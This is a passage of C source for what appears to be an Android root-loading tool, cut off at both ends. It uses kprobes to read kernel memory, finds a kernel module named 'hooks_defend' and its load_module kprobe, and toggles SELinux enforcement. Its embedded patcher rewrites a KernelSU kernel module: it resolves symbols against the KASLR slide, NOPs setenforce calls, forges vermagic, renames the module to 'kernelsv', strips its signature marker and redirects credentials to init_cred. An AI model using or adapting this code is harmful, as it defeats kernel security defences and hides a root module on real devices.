        if (!p)
        {
            out[i] = 0;
            continue;
        }
        p += strlen(key);
        errno = 0;
        out[i] = strtoull(p, &end, 0);
        if (end == p)
            out[i] = 0;
        else
            got++;
    }
    free(buf);
    rc = (got == n) ? 0 : -1;

disable:
    snprintf(path, sizeof(path), RD_INST "/events/kprobes/rd%d/enable", seq);
    fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd >= 0)
    {
        (void)write(fd, "0", 1);
        close(fd);
    }
del:
    snprintf(path, sizeof(path), "-:rd%d\n", seq);
    fd = open(RD_KPROBE, O_WRONLY | O_CLOEXEC);
    if (fd >= 0)
    {
        (void)write(fd, path, strlen(path));
        close(fd);
    }
    return rc;
}

static unsigned long long rd_u64(unsigned long long addr)
{
    unsigned long long v = 0;

    if (rd_batch(&addr, 1, &v) != 0)
        return 0;
    return v;
}

static int rd_mod_node(unsigned long long node, unsigned long long *next,
                       unsigned long long *prev, char name[17])
{
    unsigned long long a[4], v[4];

    if (node < 0xffffff0000000000ULL)
        return -1;
    a[0] = node;
    a[1] = node + 8;
    a[2] = node + 0x10;
    a[3] = node + 0x18;
    if (rd_batch(a, 4, v) != 0)
        return -1;
    *next = v[0];
    *prev = v[1];
    memcpy(name, &v[2], 8);
    memcpy(name + 8, &v[3], 8);
    name[16] = 0;
    if (v[2] >= 0xffffff0000000000ULL)
    {
        unsigned long long p0 = rd_u64(v[2]);
        unsigned long long p1 = rd_u64(v[2] + 8);

        memcpy(name, &p0, 8);
        memcpy(name + 8, &p1, 8);
        name[16] = 0;
    }
    return 0;
}

static int rd_find_module(unsigned long long modules_static,
                          unsigned long long slide,
                          unsigned long long *mod_out,
                          unsigned long long *text_base,
                          unsigned long long *text_size,
                          unsigned long long *data_base,
                          unsigned long long *data_size)
{
    unsigned long long head = modules_static + slide;
    unsigned long long n, next, prev;
    char name[17];
    int i;

    if (!modules_static)
        return -1;
    n = rd_u64(head + 8);
    for (i = 0; i < 96 && n && n != head; i++)
    {
        if (rd_mod_node(n, &next, &prev, name) != 0)
            break;
        if (!strcmp(name, "hooks_defend"))
            goto found;
        n = prev;
    }
    n = rd_u64(head);
    for (i = 0; i < 700 && n && n != head; i++)
    {
        if (rd_mod_node(n, &next, &prev, name) != 0)
            break;
        if (!strcmp(name, "hooks_defend"))
            goto found;
        n = next;
    }
    return -1;

found:
    *mod_out = n - 8;
    {
        unsigned long long a[4], v[4];

        a[0] = n - 8 + 0x1c0;
        a[1] = n - 8 + 0x1c0 + 8;
        a[2] = n - 8 + 0x1c0 + 0x48;
        a[3] = n - 8 + 0x1c0 + 0x48 + 8;
        if (rd_batch(a, 4, v) != 0)
            return -1;
        *text_base = v[0];
        *text_size = v[1];
        *data_base = v[2];
        *data_size = v[3];
    }
    return 0;
}

static unsigned long long rd_find_load_kprobe(unsigned long long load_module,
                                              unsigned long long slide,
                                              unsigned long long text_base,
                                              unsigned long long data_base,
                                              unsigned long long data_size,
                                              unsigned long long *pre_out)
{
    unsigned long long lm = load_module + slide;
    unsigned long long cand[8];
    unsigned long long off;
    int nc = 0, i;

    if (!load_module)
        return 0;
    {
        unsigned long long exp[2];
        int k;

        exp[0] = data_base + 0x2c8;
        exp[1] = data_base + 0x2f8;
        for (k = 0; k < 2; k++)
            if (rd_u64(exp[k] + 0x28) == lm)
                cand[nc++] = exp[k];
    }
    if (!nc)
    {
        for (off = 0; off + 0x48 < data_size && nc < 8; off += 8 * 32)
        {
            unsigned long long a[32], v[32];
            int n = 0, k;

            for (k = 0; k < 32 && off + 8 * k + 0x48 < data_size; k++)
                a[n++] = data_base + off + 8 * k + 0x28;
            if (n == 0 || rd_batch(a, n, v) != 0)
                break;
            for (k = 0; k < n; k++)
                if (v[k] == lm && nc < 8)
                    cand[nc++] = data_base + off + 8 * k;
        }
    }
    for (i = 0; i < nc; i++)
    {
        unsigned long long p = rd_u64(cand[i] + 0x40);

        logf("[rd] kprobe cand=%#llx pre=%#llx\n", cand[i], p);
        if (p == text_base + 0x1f60)
        {
            *pre_out = p;
            return cand[i];
        }
    }
    if (nc)
    {
        *pre_out = rd_u64(cand[0] + 0x40);
        return cand[0];
    }
    return 0;
}

static void child_restore_enforcing(void)
{
    int fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);

    if (fd < 0)
    {
        logf("[!] selinux restore open failed errno=%d\n", errno);
        return;
    }
    if (write(fd, "1", 1) == 1)
        logf("[child] selinux enforcing restored after failed load\n");
    else
        logf("[!] selinux restore write failed errno=%d\n", errno);
    close(fd);
}

/* ---- Embedded ko_patch: retarget the KernelSU LKM for this boot ---- */
#define KP_SHN_ABS 0xFFF1
#define KP_SHT_NOBITS 8
#define KP_SHT_RELA 4
#define KP_ELFCLASS64 2
#define KP_ELFDATA2LSB 1
#define KP_ELF_EHDR_SIZE 64u
#define KP_ELF_SHDR_SIZE 64u
#define KP_ELF_SYM_SIZE 24u
#define KP_ELF_RELA_SIZE 24u
#define KP_R_ADR_PREL_PG_HI21 275
#define KP_R_LDST64_ABS_LO12_NC 286
#define KP_R_ADD_ABS_LO12_NC 277
#define KP_R_AARCH64_CALL26 283
#define KP_AARCH64_NOP 0xd503201fu

struct kp_sec
{
    uint32_t name_off, type, link, info;
    uint64_t flags, addr, off, size, align, entsize;
};

struct kp_elf
{
    uint8_t *data;
    size_t len;
    uint64_t shoff;
    uint16_t shentsize;
    uint16_t shnum;
    uint16_t shstrndx;
    struct kp_sec *secs;
    const uint8_t *shstr;
    size_t shstr_size;
};

static uint16_t kp_rd16(const uint8_t *p)
{
    return (uint16_t)(p[0] | ((uint16_t)p[1] << 8));
}

static uint32_t kp_rd32(const uint8_t *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) |
           ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}

static uint64_t kp_rd64(const uint8_t *p)
{
    return (uint64_t)kp_rd32(p) | ((uint64_t)kp_rd32(p + 4) << 32);
}

static void kp_wr16(uint8_t *p, uint16_t v)
{
    p[0] = (uint8_t)v;
    p[1] = (uint8_t)(v >> 8);
}

static void kp_wr32(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)v;
    p[1] = (uint8_t)(v >> 8);
    p[2] = (uint8_t)(v >> 16);
    p[3] = (uint8_t)(v >> 24);
}

static void kp_wr64(uint8_t *p, uint64_t v)
{
    kp_wr32(p, (uint32_t)v);
    kp_wr32(p + 4, (uint32_t)(v >> 32));
}

static int kp_range_ok(uint64_t len, uint64_t off, uint64_t size)
{
    return off <= len && size <= len - off;
}

static void kp_err(char *err, size_t errlen, const char *msg)
{
    snprintf(err, errlen, "%s", msg);
}

static uint8_t *kp_read_all(const char *path, size_t *out_len)
{
    FILE *f = fopen(path, "rb");
    long n;
    uint8_t *buf;

    if (!f)
        return NULL;
    fseek(f, 0, SEEK_END);
    n = ftell(f);
    fseek(f, 0, SEEK_SET);
    if (n <= 0)
    {
        fclose(f);
        return NULL;
    }
    buf = malloc((size_t)n);
    if (!buf)
    {
        fclose(f);
        return NULL;
    }
    if (fread(buf, 1, (size_t)n, f) != (size_t)n)
    {
        free(buf);
        fclose(f);
        return NULL;
    }
    fclose(f);
    *out_len = (size_t)n;
    return buf;
}

static const char *kp_safe_str(const uint8_t *blob, size_t len, uint64_t off)
{
    if (!blob || off >= (uint64_t)len)
        return NULL;
    if (!memchr(blob + (size_t)off, 0, len - (size_t)off))
        return NULL;
    return (const char *)(blob + (size_t)off);
}

static int kp_section_name_is(const struct kp_elf *ef,
                              const struct kp_sec *s, const char *want)
{
    const char *n = kp_safe_str(ef->shstr, ef->shstr_size, s->name_off);

    return n && strcmp(n, want) == 0;
}

static int kp_elf_parse(uint8_t *data, size_t len, struct kp_elf *ef,
                        char *err, size_t errlen)
{
    uint64_t shoff;
    uint16_t shentsize, shnum, shstrndx;
    struct kp_sec *secs;
    unsigned i;

    memset(ef, 0, sizeof(*ef));
    if (len < KP_ELF_EHDR_SIZE)
    {
        kp_err(err, errlen, "elf_too_small");
        return -1;
    }
    if (data[0] != 0x7f || data[1] != 'E' || data[2] != 'L' ||
        data[3] != 'F')
    {
        kp_err(err, errlen, "elf_magic");
        return -1;
    }
    if (data[4] != KP_ELFCLASS64)
    {
        kp_err(err, errlen, "elf_not_64bit");
        return -1;
    }
    if (data[5] != KP_ELFDATA2LSB)
    {
        kp_err(err, errlen, "elf_not_little_endian");
        return -1;
    }

    shoff = kp_rd64(data + 0x28);
    shentsize = kp_rd16(data + 0x3a);
    shnum = kp_rd16(data + 0x3c);
    shstrndx = kp_rd16(data + 0x3e);
    if (shentsize != KP_ELF_SHDR_SIZE)
    {
        kp_err(err, errlen, "elf_shentsize");
        return -1;
    }
    if (shnum == 0)
    {
        kp_err(err, errlen, "elf_no_sections");
        return -1;
    }
    if (shoff > (uint64_t)len ||
        (uint64_t)shnum * shentsize > (uint64_t)len - shoff)
    {
        kp_err(err, errlen, "elf_section_table_bounds");
        return -1;
    }
    if (shstrndx >= shnum)
    {
        kp_err(err, errlen, "elf_shstrndx");
        return -1;
    }
    secs = calloc(shnum, sizeof(*secs));
    if (!secs)
    {
        kp_err(err, errlen, "elf_oom");
        return -1;
    }
    for (i = 0; i < shnum; i++)
    {
        const uint8_t *p = data + shoff + (uint64_t)i * shentsize;

        secs[i].name_off = kp_rd32(p + 0);
        secs[i].type = kp_rd32(p + 4);
        secs[i].flags = kp_rd64(p + 8);
        secs[i].addr = kp_rd64(p + 16);
        secs[i].off = kp_rd64(p + 24);
        secs[i].size = kp_rd64(p + 32);
        secs[i].link = kp_rd32(p + 40);
        secs[i].info = kp_rd32(p + 44);
        secs[i].align = kp_rd64(p + 48);
        secs[i].entsize = kp_rd64(p + 56);
    }
    for (i = 0; i < shnum; i++)
    {
        if (secs[i].type == KP_SHT_NOBITS)
            continue;
        if (!kp_range_ok((uint64_t)len, secs[i].off, secs[i].size))
        {
            free(secs);
            kp_err(err, errlen, "elf_section_bounds");
            return -1;
        }
    }
    if (secs[shstrndx].type == KP_SHT_NOBITS ||
        !kp_range_ok((uint64_t)len, secs[shstrndx].off,
                     secs[shstrndx].size))
    {
        free(secs);
        kp_err(err, errlen, "elf_shstr_bounds");
        return -1;
    }
    ef->data = data;
    ef->len = len;
    ef->shoff = shoff;
    ef->shentsize = shentsize;
    ef->shnum = shnum;
    ef->shstrndx = shstrndx;
    ef->secs = secs;
    ef->shstr = data + secs[shstrndx].off;
    ef->shstr_size = (size_t)secs[shstrndx].size;
    return 0;
}

static int kp_find_symtab(struct kp_elf *ef, int *sym_idx, int *str_idx,
                          char *err, size_t errlen)
{
    int si = -1, ti;

    for (int i = 0; i < (int)ef->shnum; i++)
        if (kp_section_name_is(ef, &ef->secs[i], ".symtab"))
        {
            si = i;
            break;
        }
    if (si < 0)
    {
        kp_err(err, errlen, "no_symtab");
        return -1;
    }
    if (ef->secs[si].type == KP_SHT_NOBITS)
    {
        kp_err(err, errlen, "symtab_bounds");
        return -1;
    }
    if (ef->secs[si].entsize != KP_ELF_SYM_SIZE)
    {
        kp_err(err, errlen, "symtab_entsize");
        return -1;
    }
    if (ef->secs[si].link >= ef->shnum)
    {
        kp_err(err, errlen, "symtab_link");
        return -1;
    }
    ti = (int)ef->secs[si].link;
    if (ef->secs[ti].type == KP_SHT_NOBITS ||
        !kp_range_ok((uint64_t)ef->len, ef->secs[ti].off,
                     ef->secs[ti].size))
    {
        kp_err(err, errlen, "strtab_bounds");
        return -1;
    }
    *sym_idx = si;
    *str_idx = ti;
    return 0;
}

static int kp_patch_symbols(uint8_t *data, size_t len, const char *syms_path,
                            uint64_t slide, int *patched_out,
                            int *missing_out, char *err, size_t errlen)
{
    struct kp_elf ef;
    int sym_idx, str_idx, rc = -1;
    int patched = 0, missing = 0;
    FILE *sf = NULL;
    char line[512];
    const struct kp_sec *symtab;
    const struct kp_sec *strtab;
    const uint8_t *str_data;
    size_t count;

    if (kp_elf_parse(data, len, &ef, err, errlen) != 0)
        return -1;
    if (kp_find_symtab(&ef, &sym_idx, &str_idx, err, errlen) != 0)
        goto out;

    symtab = &ef.secs[sym_idx];
    strtab = &ef.secs[str_idx];
    str_data = data + strtab->off;
    count = (size_t)(symtab->size / KP_ELF_SYM_SIZE);

    sf = fopen(syms_path, "r");
    if (!sf)
    {
        kp_err(err, errlen, "syms_read");
        goto out;
    }
    while (fgets(line, sizeof(line), sf))
    {
        char name[256];
        unsigned long long link;
        uint64_t addr;

        if (sscanf(line, "%255s %llx", name, &link) != 2)
            continue;
        addr = (uint64_t)link + slide;

        for (size_t i = 1; i < count; i++)
        {
            uint8_t *e = data + symtab->off + (uint64_t)i * KP_ELF_SYM_SIZE;
            const char *sn;

            if (kp_rd16(e + 6) != 0)
                continue;
            sn = kp_safe_str(str_data, (size_t)strtab->size,
                             kp_rd32(e + 0));
            if (!sn || strcmp(sn, name) != 0)
                continue;
            kp_wr16(e + 6, KP_SHN_ABS);
            kp_wr64(e + 8, addr);
            patched++;
            break;
        }
    }
    for (size_t i = 1; i < count; i++)
    {
        const uint8_t *e = data + symtab->off + (uint64_t)i * KP_ELF_SYM_SIZE;

        if (kp_rd16(e + 6) == 0 && kp_rd32(e + 0) != 0)
            missing++;
    }
    *patched_out = patched;
    *missing_out = missing;
    rc = 0;

out:
    if (sf)
        fclose(sf);
    free(ef.secs);
    return rc;
}

static int kp_patch_noenforce(uint8_t *data, size_t len, char *err,
                              size_t errlen)
{
    struct kp_elf ef;
    int sym_i = -1, str_i = -1;
    int patched = 0, bad = 0;

    if (kp_elf_parse(data, len, &ef, err, errlen) != 0)
        return -1;
    if (kp_find_symtab(&ef, &sym_i, &str_i, err, errlen) != 0)
    {
        free(ef.secs);
        logf("NOENFORCE=absent\n");
        return 0;
    }
    if (ef.secs[sym_i].size % KP_ELF_SYM_SIZE != 0 ||
        ef.secs[sym_i].size / KP_ELF_SYM_SIZE > UINT32_MAX)
    {
        free(ef.secs);
        kp_err(err, errlen, "noenforce_symtab");
        return -1;
    }
    for (int si = 0; si < (int)ef.shnum; si++)
    {
        const struct kp_sec *rela = &ef.secs[si];
        uint32_t target_i;
        const struct kp_sec *target;
        size_t relcount;

        if (rela->type != KP_SHT_RELA ||
            rela->entsize != KP_ELF_RELA_SIZE || rela->size == 0)
            continue;
        if (rela->off > len || rela->size > len - rela->off)
            continue;
        target_i = rela->info;
        if (target_i >= ef.shnum)
            continue;
        target = &ef.secs[target_i];
        if (target->type == KP_SHT_NOBITS || target->off > len ||
            target->size > len - target->off)
            continue;
        relcount = (size_t)(rela->size / KP_ELF_RELA_SIZE);
        for (size_t ri = 0; ri < relcount; ri++)
        {
            uint8_t *r = data + rela->off + ri * KP_ELF_RELA_SIZE;
            uint64_t off = kp_rd64(r);
            uint64_t info = kp_rd64(r + 8);
            uint32_t sym = (uint32_t)(info >> 32);
            uint32_t type = (uint32_t)(info & 0xffffffffu);
            const uint8_t *se;
            const char *name;
            uint32_t insn;

            if (type != KP_R_AARCH64_CALL26 || sym == 0 ||
                sym >= ef.secs[sym_i].size / KP_ELF_SYM_SIZE)
                continue;
            se = data + ef.secs[sym_i].off + (uint64_t)sym * KP_ELF_SYM_SIZE;
            name = kp_safe_str(data + ef.secs[str_i].off,
                               (size_t)ef.secs[str_i].size,
                               kp_rd32(se));
            if (!name || strcmp(name, "setenforce") != 0)
                continue;
            if (off > target->size || target->size - off < 4)
            {
                bad++;
                continue;
            }
            insn = kp_rd32(data + target->off + off);
            if ((insn & 0xFC000000u) != 0x94000000u)
            {
                bad++;
                continue;
            }
            kp_wr32(data + target->off + off, KP_AARCH64_NOP);
            kp_wr64(r + 8, 0);
            kp_wr64(r + 16, 0);
            patched++;
        }
    }
    free(ef.secs);
    if (patched)
        logf("NOENFORCE=patched count=%d\n", patched);
    else
        logf("NOENFORCE=absent%s\n", bad ? " bad_reloc" : "");
    return 0;
}

static int kp_patch_vermagic(uint8_t **pdata, size_t *plen,
                             const char *magic, char *err, size_t errlen)
{
    uint8_t *data = *pdata;
    size_t len = *plen;
    struct kp_elf ef;
    int idx = -1;
    size_t old_off, old_size, magic_len, new_size, new_off, i;
    uint8_t *blob, *grown;

    if (kp_elf_parse(data, len, &ef, err, errlen) != 0)
        return -1;
    for (int s = 0; s < (int)ef.shnum; s++)
        if (kp_section_name_is(&ef, &ef.secs[s], ".modinfo"))
        {
            idx = s;
            break;
        }
    if (idx < 0)
    {
        kp_err(err, errlen, "no_modinfo");
        free(ef.secs);
        return -1;
    }
    if (ef.secs[idx].type == KP_SHT_NOBITS ||
        !kp_range_ok((uint64_t)len, ef.secs[idx].off, ef.secs[idx].size))
    {
        kp_err(err, errlen, "modinfo_bounds");
        free(ef.secs);
        return -1;
    }
    old_off = (size_t)ef.secs[idx].off;
    old_size = (size_t)ef.secs[idx].size;
    magic_len = strlen(magic);
    if (magic_len > SIZE_MAX - 10 ||
        old_size > SIZE_MAX - 10 - magic_len)
    {
        kp_err(err, errlen, "oom");
        free(ef.secs);
        return -1;
    }
    new_size = old_size + 10 + magic_len;
    blob = malloc(new_size);
    if (!blob)
    {
        kp_err(err, errlen, "oom");
        free(ef.secs);
        return -1;
    }
    memcpy(blob, data + old_off, old_size);
    for (i = 0; i + 9 <= old_size; i++)
        if (memcmp(blob + i, "vermagic=", 9) == 0)
            memcpy(blob + i, "zermagic=", 9);
    memcpy(blob + old_size, "vermagic=", 9);
    memcpy(blob + old_size + 9, magic, magic_len);
    blob[old_size + 9 + magic_len] = 0;
    new_off = len;
    grown = realloc(data, new_off + new_size);
    if (!grown)
    {
        free(blob);
        kp_err(err, errlen, "oom");
        free(ef.secs);
        return -1;
    }
    data = grown;
    *pdata = data;
    memcpy(data + new_off, blob, new_size);
    *plen = new_off + new_size;
    {
        uint8_t *hdr = data + ef.shoff + (uint64_t)idx * ef.shentsize;

        kp_wr64(hdr + 24, new_off);
        kp_wr64(hdr + 32, new_size);
    }
    free(blob);
    free(ef.secs);
    return 0;
}

static int kp_patch_modname(uint8_t *data, size_t len, const char *new_name,
                            char *err, size_t errlen)
{
    struct kp_elf ef;
    size_t new_len = strlen(new_name);

    if (kp_elf_parse(data, len, &ef, err, errlen) == 0)
    {
        for (int s = 0; s < (int)ef.shnum; s++)
        {
            if (kp_section_name_is(&ef, &ef.secs[s],
                                   ".gnu.linkonce.this_module"))
            {
                size_t off = (size_t)ef.secs[s].off;

                if (off + 0x18 + 56 <= len)
                {
                    memset(data + off + 0x18, 0, 56);
                    strncpy((char *)(data + off + 0x18), new_name, 55);
                }
                break;
            }
        }
        free(ef.secs);
    }
    for (size_t i = 0; i + 13 <= len; i++)
        if (memcmp(data + i, "name=kernelsu", 13) == 0)
            memcpy(data + i + 5, new_name, new_len);
    return 0;
}

/*
 * Equivalent of the track_throne patch: rewrite the ksu_cred ADRP/LDR pair
 * in track_throne to init_cred so the manager lists the installed state.
 */
static int kp_patch_track_throne(uint8_t **pdata, size_t *plen,
                                 char *err, size_t errlen)
{
    uint8_t *data = *pdata;
    size_t len = *plen;
    struct kp_elf ef;
    int sym_i = -1, str_i = -1, text_i = -1, rela_i = -1;
    int track_idx = -1, ksu_idx = -1, already = 0;
    uint64_t track_val = 0, track_size = 0, track_end;
    uint64_t adrp_off = UINT64_MAX, ldr_off = UINT64_MAX;
    uint32_t adrp_type = 0;
    size_t relcount, relentsize, old_str_size, old_sym_size, new_sym_index;
    int patched = 0;

    if (kp_elf_parse(data, len, &ef, err, errlen) != 0)
        return -1;
    for (int i = 0; i < (int)ef.shnum; i++)
    {
        const char *n = kp_safe_str(ef.shstr, ef.shstr_size,
                                    ef.secs[i].name_off);

        if (!n)
            continue;
        if (!strcmp(n, ".symtab"))
            sym_i = i;
        else if (!strcmp(n, ".strtab"))
            str_i = i;
        else if (!strcmp(n, ".text"))
            text_i = i;
        else if (!strcmp(n, ".rela.text"))
            rela_i = i;
    }
    if (sym_i < 0 || str_i < 0 || text_i < 0)
    {
        logf("TRACK_THRONE=absent\n");
        free(ef.secs);
        return 0;
    }
    if (rela_i < 0)
    {
        for (int i = 0; i < (int)ef.shnum; i++)
            if (ef.secs[i].type == KP_SHT_RELA &&
                ef.secs[i].info == (uint32_t)text_i)
            {
                rela_i = i;
                break;
            }
    }
    if (rela_i < 0)
    {
        logf("TRACK_THRONE=absent\n");
        free(ef.secs);
        return 0;
    }
    if (ef.secs[sym_i].type == KP_SHT_NOBITS ||
        !kp_range_ok((uint64_t)len, ef.secs[sym_i].off,
                     ef.secs[sym_i].size))
    {
        kp_err(err, errlen, "symtab_bounds");
        free(ef.secs);
        return -1;
    }
    if (ef.secs[sym_i].entsize != KP_ELF_SYM_SIZE ||
        ef.secs[sym_i].link >= ef.shnum)
    {
        kp_err(err, errlen, "symtab_bad");
        free(ef.secs);
        return -1;
    }
    str_i = (int)ef.secs[sym_i].link;
    if (ef.secs[str_i].type == KP_SHT_NOBITS ||
        !kp_range_ok((uint64_t)len, ef.secs[str_i].off,
                     ef.secs[str_i].size))
    {
        kp_err(err, errlen, "strtab_bounds");
        free(ef.secs);
        return -1;
    }
    if (ef.secs[text_i].type == KP_SHT_NOBITS ||
        !kp_range_ok((uint64_t)len, ef.secs[text_i].off,
                     ef.secs[text_i].size))
    {
        kp_err(err, errlen, "text_bounds");
        free(ef.secs);
        return -1;
    }
    if (ef.secs[rela_i].type == KP_SHT_NOBITS ||
        !kp_range_ok((uint64_t)len, ef.secs[rela_i].off,
                     ef.secs[rela_i].size) ||
        ef.secs[rela_i].entsize != KP_ELF_RELA_SIZE)
    {
        kp_err(err, errlen, "rela_text_bounds");
        free(ef.secs);
        return -1;
    }
    old_str_size = (size_t)ef.secs[str_i].size;
    old_sym_size = (size_t)ef.secs[sym_i].size;

    for (size_t i = 1; i < old_sym_size / KP_ELF_SYM_SIZE; i++)
    {
        const uint8_t *e = data + ef.secs[sym_i].off +
                           (uint64_t)i * KP_ELF_SYM_SIZE;
        const char *sn = kp_safe_str(data + ef.secs[str_i].off,
                                     old_str_size, kp_rd32(e + 0));

        if (!sn)
            continue;
        if (!strcmp(sn, "track_throne"))
        {
            track_idx = (int)i;
            track_val = kp_rd64(e + 8);
            track_size = kp_rd64(e + 16);
        }
        else if (!strcmp(sn, "ksu_cred"))
            ksu_idx = (int)i;
        else if (!strcmp(sn, "init_cred"))
            already = 1;
    }
    if (already)
    {
        free(ef.secs);
        logf("TRACK_THRONE=already\n");
        return 0;
    }
    if (track_idx < 0 || ksu_idx < 0)
    {
        free(ef.secs);
        logf("TRACK_THRONE=absent\n");
        return 0;
    }
    {
        uint64_t span = track_size ? track_size : 0x1000;

        if (track_val > UINT64_MAX - span)
        {
            kp_err(err, errlen, "track_range");
            free(ef.secs);
            return -1;
        }
        track_end = track_val + span;
    }
    relentsize = (size_t)ef.secs[rela_i].entsize;
    relcount = (size_t)(ef.secs[rela_i].size / relentsize);
    for (size_t i = 0; i < relcount; i++)
    {
        const uint8_t *r = data + ef.secs[rela_i].off + i * relentsize;
        uint64_t off = kp_rd64(r + 0);
        uint64_t info = kp_rd64(r + 8);
        uint32_t sym = (uint32_t)(info >> 32);
        uint32_t type = (uint32_t)(info & 0xffffffffu);

        if (sym != (uint32_t)ksu_idx || off < track_val || off >= track_end)
            continue;
        if (type == KP_R_ADR_PREL_PG_HI21 && adrp_off == UINT64_MAX)
        {
            adrp_off = off;
            adrp_type = type;
        }
        else if ((type == KP_R_LDST64_ABS_LO12_NC ||
                  type == KP_R_ADD_ABS_LO12_NC) &&
                 ldr_off == UINT64_MAX)
            ldr_off = off;
    }
    if (adrp_off == UINT64_MAX || ldr_off == UINT64_MAX)
    {
        free(ef.secs);
        logf("TRACK_THRONE=no_reloc\n");
        return 0;
    }
    if (ldr_off > ef.secs[text_i].size ||
        ef.secs[text_i].size - ldr_off < 4 ||
        adrp_off > ef.secs[text_i].size ||
        ef.secs[text_i].size - adrp_off < 4)
    {
        kp_err(err, errlen, "text_out_of_bounds");
        free(ef.secs);
        return -1;
    }
    {
        uint32_t insn = kp_rd32(data + ef.secs[text_i].off + ldr_off);
        uint32_t adrp_insn;
        uint32_t rd, rn;

        if ((insn & 0xFFC00000u) != 0xF9400000u ||
            (insn & 0x003FFC00u) != 0)
        {
            free(ef.secs);
            logf("TRACK_THRONE=bad_instr:%#x\n", insn);
            return 0;
        }
        rd = insn & 0x1F;
        rn = (insn >> 5) & 0x1F;
        adrp_insn = kp_rd32(data + ef.secs[text_i].off + adrp_off);
        if ((adrp_insn & 0x9F000000u) != 0x90000000u ||
            (adrp_insn & 0x1Fu) != rn)
        {
            free(ef.secs);
            logf("TRACK_THRONE=bad_adrp:%#x\n", adrp_insn);
            return 0;
        }
        {
            size_t new_str_off = *plen;
            size_t add = old_str_size + 10;
            uint8_t *grown, *sh;

            if (add < old_str_size || new_str_off > SIZE_MAX - add)
            {
                kp_err(err, errlen, "oom");
                free(ef.secs);
                return -1;
            }
            grown = realloc(data, new_str_off + add);
            if (!grown)
            {
                kp_err(err, errlen, "oom");
                free(ef.secs);
                return -1;
            }
            data = grown;
            *pdata = data;
            *plen = new_str_off + add;
            memcpy(data + new_str_off, data + ef.secs[str_i].off,
                   old_str_size);
            memcpy(data + new_str_off + old_str_size, "init_cred", 9);
            data[new_str_off + old_str_size + 9] = 0;
            sh = data + ef.shoff + (uint64_t)str_i * ef.shentsize;
            kp_wr64(sh + 24, new_str_off);
            kp_wr64(sh + 32, old_str_size + 10);
        }
        {
            size_t new_sym_off = *plen;
            size_t add = old_sym_size + KP_ELF_SYM_SIZE;
            uint8_t *grown, *ne, *sh;

            new_sym_index = old_sym_size / KP_ELF_SYM_SIZE;
            if (add < old_sym_size || new_sym_off > SIZE_MAX - add)
            {
                kp_err(err, errlen, "oom");
                free(ef.secs);
                return -1;
            }
            grown = realloc(data, new_sym_off + add);
            if (!grown)
            {
                kp_err(err, errlen, "oom");
                free(ef.secs);
                return -1;
            }
            data = grown;
            *pdata = data;
            *plen = new_sym_off + add;
            memcpy(data + new_sym_off, data + ef.secs[sym_i].off,
                   old_sym_size);
            ne = data + new_sym_off + old_sym_size;
            memset(ne, 0, KP_ELF_SYM_SIZE);
            kp_wr32(ne + 0, (uint32_t)old_str_size);
            ne[4] = 1 << 4;
            kp_wr16(ne + 6, 0);
            sh = data + ef.shoff + (uint64_t)sym_i * ef.shentsize;
            kp_wr64(sh + 24, new_sym_off);
            kp_wr64(sh + 32, old_sym_size + KP_ELF_SYM_SIZE);
        }
        {
            uint32_t add_insn = 0x91000000u | (rn << 5) | rd;

            for (size_t i = 0; i < relcount; i++)
            {
                uint8_t *r = data + ef.secs[rela_i].off + i * relentsize;
                uint64_t off = kp_rd64(r + 0);
                uint64_t info;

                if (off != adrp_off && off != ldr_off)
                    continue;
                info = kp_rd64(r + 8);
                if (off == adrp_off)
                    info = ((uint64_t)new_sym_index << 32) | adrp_type;
                else
                {
                    info = ((uint64_t)new_sym_index << 32) |
                           KP_R_ADD_ABS_LO12_NC;
                    kp_wr32(data + ef.secs[text_i].off + ldr_off,
                            add_insn);
                }
                kp_wr64(r + 8, info);
                patched++;
            }
        }
        free(ef.secs);
        if (patched != 2)
        {
            logf("TRACK_THRONE=partial:%d\n", patched);
            return 0;
        }
        logf("TRACK_THRONE=patched track=%#llx adrp=%#llx ldr=%#llx rd=x%u\n",
             (unsigned long long)track_val, (unsigned long long)adrp_off,
             (unsigned long long)ldr_off, rd);
        return 0;
    }
}

static int ko_patch_cli(int argc, char **argv)
{
    char err[64];
    char vermagic[512];
    size_t len = 0;
    uint8_t *data;
    uint64_t slide;
    int patched = 0, missing = 0;
    char *tmp;
    size_t tmp_len;
    FILE *out;
    size_t put;
    int werr = 0;

    if (argc != 6)
    {
        logf("usage: ko_patch <in.ko> <out.ko> <syms.txt> "
             "<slide_hex> <vermagic>\n");
        return 2;
    }
    data = kp_read_all(argv[1], &len);
    if (!data)
    {
        logf("ERR=read:%d\n", errno);
        return 1;
    }
    slide = strtoull(argv[4], NULL, 0);

    if (kp_patch_track_throne(&data, &len, err, sizeof(err)) != 0)
    {
        logf("ERR=track_throne:%s\n", err);
        free(data);
        return 1;
    }
    if (kp_patch_noenforce(data, len, err, sizeof(err)) != 0)
    {
        logf("ERR=noenforce:%s\n", err);
        free(data);
        return 1;
    }
    if (kp_patch_symbols(data, len, argv[3], slide, &patched, &missing,
                         err, sizeof(err)) != 0)
    {
        logf("ERR=symbols:%s\n", err);
        free(data);
        return 1;
    }
    if (kp_patch_modname(data, len, "kernelsv", err, sizeof(err)) != 0)
    {
        logf("ERR=modname:%s\n", err);
        free(data);
        return 1;
    }
    snprintf(vermagic, sizeof(vermagic),
             "%s SMP preempt mod_unload modversions aarch64", argv[5]);
    if (kp_patch_vermagic(&data, &len, vermagic, err, sizeof(err)) != 0)
    {
        logf("ERR=vermagic:%s\n", err);
        free(data);
        return 1;
    }
    if (kp_patch_modname(data, len, "kernelsv", err, sizeof(err)) != 0)
    {
        logf("ERR=modname:%s\n", err);
        free(data);
        return 1;
    }
    {
        static const char sig_marker[] = "~Module signature appended~\n";
        size_t mlen = sizeof(sig_marker) - 1;

        if (len > mlen &&
            memcmp(data + len - mlen, sig_marker, mlen) == 0)
        {
            len -= mlen;
            logf("SIG_STRIP=stripped %zu bytes\n", mlen);
        }
    }
    tmp_len = strlen(argv[2]) + 32;
    tmp = malloc(tmp_len);
    if (!tmp)
    {
        logf("ERR=write:%d\n", ENOMEM);
        free(data);
        return 1;
    }
    snprintf(tmp, tmp_len, "%s.tmp.%ld", argv[2], (long)getpid());
    out = fopen(tmp, "wb");
    if (!out)
    {
        int e = errno;

        logf("ERR=write:%d\n", e);
        free(tmp);
        free(data);
        return 1;
    }
    put = fwrite(data, 1, len, out);
    if (put != len)
        werr = EIO;
